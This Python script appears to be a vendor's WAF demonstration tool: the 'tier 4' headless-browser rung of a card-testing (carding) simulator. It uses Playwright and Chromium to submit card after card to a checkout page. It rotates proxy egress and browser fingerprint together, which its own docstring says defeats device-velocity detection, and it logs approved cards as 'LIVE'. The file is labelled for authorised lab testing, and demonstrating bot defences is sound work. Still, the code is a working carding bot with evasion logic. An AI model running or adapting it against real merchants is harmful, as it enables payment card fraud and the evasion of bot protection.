#!/usr/bin/env python3
"""Tier 4 -- headless browser carding.

A real Chromium executes the page's JavaScript, so a JS challenge that stops
tier 2/3 dead is solved automatically here. The form is filled through the DOM
and submitted like a human would.

What remains visible to the WAF is the thing a browser cannot hide: one device
pushing card after card. Browser Integrity Verification flags the automation
framework itself, and device-level velocity catches the fingerprint testing
dozens of cards in a row. Both are Advanced Bot Protection features -- confirm
the tenant is licensed before demonstrating this rung.

Setup:
    pip install playwright && playwright install chromium

AUTHORISED LABORATORY USE ONLY. Simulates payment card fraud; run only
against systems you own or have written permission to test. See NOTICE.

Copyright 2026 Barracuda Networks, Inc. Licensed under the Apache License 2.0.
"""

import time

from playwright.sync_api import TimeoutError as PlaywrightTimeout
from playwright.sync_api import sync_playwright

import labcards


def fill_and_submit(page, checkout_url, record, timeout_ms):
    page.goto(checkout_url, timeout=timeout_ms, wait_until="domcontentloaded")
    page.fill("#cardholder", "A Shopper")
    page.fill("#card_number", record["pan"])
    page.fill("#exp_month", record["exp_month"])
    page.fill("#exp_year", record["exp_year"])
    page.fill("#cvv", record["cvv"])
    page.fill("#postcode", "SW1A 1AA")
    page.click("button[type=submit]")
    page.wait_for_load_state("domcontentloaded", timeout=timeout_ms)
    return labcards.classify(200, page.content())


def main():
    parser = labcards.base_parser(__doc__.splitlines()[0])
    parser.add_argument("--headed", action="store_true",
                        help="show the browser window (useful on a demo screen)")
    parser.add_argument("--cards-per-context", type=int, default=0,
                        help="rotate the browser context every N cards (0 = never, "
                             "which is the single-fingerprint case the WAF should catch)")
    parser.add_argument("--delay", type=float, default=1.0,
                        help="seconds between cards")
    args = parser.parse_args()
    labcards.preflight(args)

    egress = labcards.build_egress(args)
    try:
        # Fail before Chromium starts, not three contexts into a demo run.
        egress.playwright_proxy()
    except labcards.EgressError as exc:
        raise SystemExit(f"\n{exc}\n") from None

    dump = labcards.build_dump(args.count, args.secret, args.seed)
    checkout_url = args.target.rstrip("/") + "/checkout"
    tally = labcards.Tally()
    timeout_ms = int(args.timeout * 1000)
    started = time.time()

    def new_context(browser):
        """A context carrying the current egress identity.

        Built per context rather than per browser so that rotating the
        fingerprint and rotating the address happen together. A new device on
        the same address, or the same device on a new address, are both
        incoherent stories; device velocity is only truly defeated when the
        pair moves at once.
        """
        return browser.new_context(ignore_https_errors=args.insecure,
                                   proxy=egress.playwright_proxy(),
                                   extra_http_headers=egress.extra_headers())

    print(f"tier 4: driving Chromium through {args.count} cards at {checkout_url}")
    print(f"egress: {egress.describe()}\n")

    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=not args.headed)
        context = new_context(browser)
        page = context.new_page()

        for index, record in enumerate(dump):
            if args.cards_per_context and index and index % args.cards_per_context == 0:
                page.close()
                context.close()
                egress.rotate()
                context = new_context(browser)
                page = context.new_page()

            try:
                outcome = fill_and_submit(page, checkout_url, record, timeout_ms)
            except PlaywrightTimeout:
                outcome = labcards.ERROR_TIMEOUT
            except Exception as exc:
                outcome = labcards.classify_browser_exception(exc)
                print(f"  {record['pan']}  {outcome}: {type(exc).__name__}")

            tally.add(outcome, record)
            if outcome == "approved":
                print(f"  {record['pan']}  exp {record['exp_month']}/{record['exp_year']}  "
                      f"cvv {record['cvv']}  LIVE")
            elif outcome in ("blocked", "challenge"):
                print(f"  {record['pan']}  {outcome}")

            time.sleep(args.delay)

        page.close()
        context.close()
        browser.close()

    print(tally.summary(time.time() - started))
    labcards.save_live(args.out, tally.live)


if __name__ == "__main__":
    main()
